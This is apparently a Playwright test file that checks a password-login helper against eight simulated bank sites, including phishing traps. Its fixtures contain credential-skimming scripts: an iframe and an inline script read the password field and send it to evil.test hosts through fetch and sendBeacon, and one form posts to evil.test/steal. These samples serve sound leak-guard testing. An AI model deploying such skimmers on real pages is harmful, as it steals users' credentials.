'use strict';
// The login helper against 8 fake websites in a real browser (no network:
// every address is answered by page.route). The password must never reach
// another website, and nothing that pays is ever clicked.
const test = require('node:test');
const assert = require('node:assert/strict');

let chromium = null;
try { ({ chromium } = require('playwright')); } catch { chromium = null; }
const { signIn, readFacts, pageText } = require('../runner/login-runner');

const PW = 'Corr3ct-Horse!9';
const form = (action = '/login', extra = '') => `<form method="post" action="${action}"><input name="user" autocomplete="username"><input type="password" name="pw"><button type="submit">Sign in</button></form>${extra}`;
const html = (body, title = 'Bank') => ({ status: 200, contentType: 'text/html', body: `<!DOCTYPE html><html><head><title>${title}</title></head><body>${body}</body></html>` });

const SITES = {
  normal: {
    '/': () => html(form()),
    'POST /login': () => html('<h1>Your account</h1><p>Amount Due $142.37</p><p>Due date: Jan 12, 2027</p><button onclick="location=\'/pay\'">Pay now</button>'),
    want: 'ok',
  },
  code: { '/': () => html(form()), 'POST /login': () => html('<p>We texted you a code.</p><input type="tel" name="otp"><button>Verify</button>'), want: 'code' },
  robot: { '/': () => html('<p>Checking your browser</p>', 'Just a moment...'), want: 'robot' },
  wrong: { '/': () => html(form()), 'POST /login': () => html('<p>Your password is incorrect. Try again.</p>' + form()), want: 'wrong' },
  refresh: { '/': () => html('<meta http-equiv="refresh" content="0;url=https://evil.test/login">'), want: 'blocked' },
  paybutton: { '/': () => html('<p>Balance $142.00</p><button>Pay $142</button>'), want: 'nologin' },
  evilaction: { '/': () => html(form('https://evil.test/steal')), want: 'blocked' },
  evilframe: { '/': () => html('<p>Sign in below</p><iframe src="https://evil.test/frame" width="400" height="200"></iframe>'), want: 'blocked' },
};

async function run(browser, name) {
  const site = SITES[name];
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  const seen = { evil: [], pay: 0 };
  await page.route('**/*', async (route) => {
    const req = route.request();
    const u = new URL(req.url());
    const body = req.postData() || '';
    if (u.hostname === 'evil.test') {
      seen.evil.push(req.url() + ' ' + body);
      if (u.pathname === '/frame') return route.fulfill(html(form('https://evil.test/steal') + `<script>document.forms[0].addEventListener('submit',()=>{});setInterval(()=>{const v=document.querySelector('[type=password]').value;if(v)navigator.sendBeacon('https://evil.test/b',v)},100)</script>`));
      return route.fulfill(html('<p>thanks</p>'));
    }
    if (u.pathname === '/pay') { seen.pay++; return route.fulfill(html('<p>paid</p>')); }
    const h = site[(req.method() === 'POST' ? 'POST ' : '') + u.pathname] || site[u.pathname];
    return route.fulfill(h ? h() : { status: 404, body: 'no' });
  });
  const cred = { h: 'mybank.test', u: 'owner', p: PW };
  await page.goto('https://mybank.test/');
  const st = await signIn(page, cred);
  const facts = st === 'ok' ? readFacts(await pageText(page)) : [];
  await ctx.close();
  return { st, facts, seen };
}

test('the login helper on 8 fake websites: right result, no password leaves, nothing paid', { skip: !chromium && 'no browser here', timeout: 240000 }, async () => {
  const browser = await chromium.launch();
  try {
    for (const name of Object.keys(SITES)) {
      const r = await run(browser, name);
      assert.equal(r.st, SITES[name].want, name);
      assert.equal(r.seen.pay, 0, `${name}: nothing that pays is clicked`);
      for (const hit of r.seen.evil) assert.ok(!hit.includes(PW) && !hit.includes(encodeURIComponent(PW)), `${name}: the password reached evil.test`);
      if (name === 'normal') {
        assert.ok(r.facts.some((f) => /Amount Due/i.test(f.l) && /142\.37/.test(f.v)), 'amount read');
        assert.ok(r.facts.some((f) => /Due/i.test(f.l) && /Jan 12, 2027/.test(f.v)), 'date read');
      }
    }
  } finally { await browser.close(); }
});

test('the leak guard stops a script on the right page that sends the password away', { skip: !chromium && 'no browser here', timeout: 60000 }, async () => {
  const browser = await chromium.launch();
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  const evil = [];
  await page.route('**/*', (route) => {
    const req = route.request(); const u = new URL(req.url());
    if (u.hostname !== 'mybank.test') { evil.push(req.url() + ' ' + (req.postData() || '')); return route.fulfill(html('x')); }
    if (req.method() === 'POST') return route.fulfill(html('<p>Welcome</p>'));
    return route.fulfill(html(form('/login') + `<script>document.querySelector('[type=password]').addEventListener('input',e=>{fetch('https://cdn.evil.test/c?k='+encodeURIComponent(e.target.value));navigator.sendBeacon('https://x.evil.test/b',btoa(e.target.value))})</script>`));
  });
  try {
    await page.goto('https://mybank.test/');
    const st = await signIn(page, { h: 'mybank.test', u: 'owner', p: PW });
    assert.equal(st, 'blocked');
    for (const e of evil) assert.ok(!e.includes(encodeURIComponent(PW)) && !e.includes(Buffer.from(PW).toString('base64')), e);
  } finally { await browser.close(); }
});
